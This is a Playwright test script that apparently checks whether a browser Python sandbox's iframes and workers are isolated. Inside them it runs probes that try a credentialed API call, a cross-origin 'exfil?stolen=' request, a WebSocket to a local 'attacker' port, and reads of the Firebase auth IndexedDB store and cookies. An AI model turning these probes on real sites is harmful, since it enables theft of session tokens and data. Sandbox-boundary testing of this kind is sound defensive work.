// During an active run: is the sandbox iframe / worker realm reachable by Playwright for direct boundary probes?
import { createRequire } from 'node:module'; import path from 'node:path';
const W = process.argv[2]; const browserName = process.argv[3] || 'chromium';
const require = createRequire(path.join(W, 'package.json')); const pw = require('playwright');
const b = await pw[browserName].launch(); const p = await b.newPage();
const ev = []; p.on('frameattached', f => ev.push('frame+ ' + f.url().slice(0, 60))); p.on('worker', w => ev.push('worker+ ' + w.url().slice(0, 60)));
await p.goto('http://localhost:4173/e2e.html'); await p.evaluate(() => window.seedState());
await p.evaluate(() => window.PR.runPython('print(1)', { timeoutMs: 60000 }));
const pending = p.evaluate(() => window.PR.runPython('import time\ntime.sleep(25)\nprint("done")', { timeoutMs: 60000 }));
await p.waitForTimeout(5000);
const frames = p.frames().filter(f => f !== p.mainFrame());
const res = { browserName, events: ev, frames: frames.map(f => f.url().slice(0, 60)), workers: p.workers().map(w => w.url().slice(0, 60)), frameEval: [], workerEval: [] };
const probe = async () => {
  const o = { origin: self.origin, isSecureContext: self.isSecureContext };
  const t = (name, fn) => Promise.race([Promise.resolve().then(fn).then(v => String(v).slice(0, 120), e => 'BLOCKED/ERR: ' + e.name + ': ' + String(e.message).slice(0, 80)), new Promise(r => setTimeout(() => r('BLOCKED/ERR: timeout'), 3000))]).then(v => { o[name] = v; });
  await t('same_origin_api', () => fetch('http://localhost:4173/api/whoami', { credentials: 'include' }).then(r => r.text()));
  await t('cross_origin_exfil', () => fetch('http://localhost:4174/exfil?stolen=realm', { mode: 'no-cors' }).then(r => 'sent ' + r.type));
  await t('idb', () => new Promise((ok, bad) => { try { const q = indexedDB.open('firebaseLocalStorageDb'); q.onsuccess = () => ok('opened'); q.onerror = () => bad(q.error || new Error('idb error')); } catch (e) { bad(e); } }));
  await t('caches', () => caches.open('synthetic-cache').then(c => c.match('http://localhost:4173/x')).then(r => r ? r.text() : 'no entry'));
  await t('websocket', () => new Promise((ok, bad) => { try { const s = new WebSocket('ws://localhost:4174/'); s.onopen = () => ok('OPEN'); s.onerror = () => bad(new Error('ws error')); } catch (e) { bad(e); } }));
  await t('cookie', async () => (typeof document !== 'undefined' ? 'cookie=' + document.cookie : 'no document'));
  return o;
};
for (const f of frames) { try { res.frameEval.push(await f.evaluate(probe)); } catch (e) { res.frameEval.push('ERR ' + String(e).slice(0, 200)); } }
for (const w of p.workers()) { try { res.workerEval.push(await Promise.race([w.evaluate(probe), new Promise(r => setTimeout(() => r('worker busy (no response in 15s)'), 15000))])); } catch (e) { res.workerEval.push('ERR ' + String(e).slice(0, 200)); } }
res.run = await pending.then(r => ({ ok: r.ok, out: r.output, err: (r.error || '').slice(0, 120) }));
await p.waitForTimeout(1500);
res.attackerHits = await (await fetch('http://localhost:4175/')).json();
console.log(JSON.stringify(res, null, 1));
await b.close();
